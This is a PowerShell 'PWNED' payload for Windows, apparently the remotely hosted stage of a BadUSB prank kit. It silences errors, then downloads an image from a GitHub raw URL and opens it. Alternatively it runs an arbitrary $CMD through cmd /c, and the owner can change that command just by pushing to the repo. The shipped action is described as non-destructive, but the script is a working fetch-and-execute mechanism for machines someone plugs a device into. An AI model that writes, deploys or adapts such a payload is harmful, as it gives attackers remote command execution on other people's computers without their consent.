# PWNED master payload (Windows). Non-destructive.
#
# ================= SWAP THE PAYLOAD (edit, then push) =================
# Default: download an image from assets/ and open it.
$IMG = 'pwned.png'      # any image file sitting in this repo's assets/ folder
#
# OR run a program / animation instead. Set $CMD and $IMG is ignored:
$CMD = ''
#   $CMD = 'start https://your.link.here'   # open a web page / web animation
#   $CMD = 'start ms-settings:'             # launch an app
#   $CMD = 'powershell -c "1..999|%{...}"'  # your own console animation
# After editing: git commit -am "swap payload" && git push
# =====================================================================

$ErrorActionPreference = 'SilentlyContinue'
$Base = 'https://raw.githubusercontent.com/ewanvnk-coder/badusb-pwntest/main'

Write-Host ''
Write-Host '  [*] PWNED payload running...' -ForegroundColor Green

# --- app / animation mode ---
if ($CMD -ne '') {
    Write-Host "  [*] launching: $CMD"
    cmd /c $CMD
    Write-Host '  [+] done. nothing was changed.'
    return
}

# --- image mode ---
$out = Join-Path $env:TEMP $IMG
Invoke-WebRequest -UseBasicParsing "$Base/assets/$IMG" -OutFile $out
Start-Process $out
Write-Host '  [+] PWNED. nothing was changed.' -ForegroundColor Red
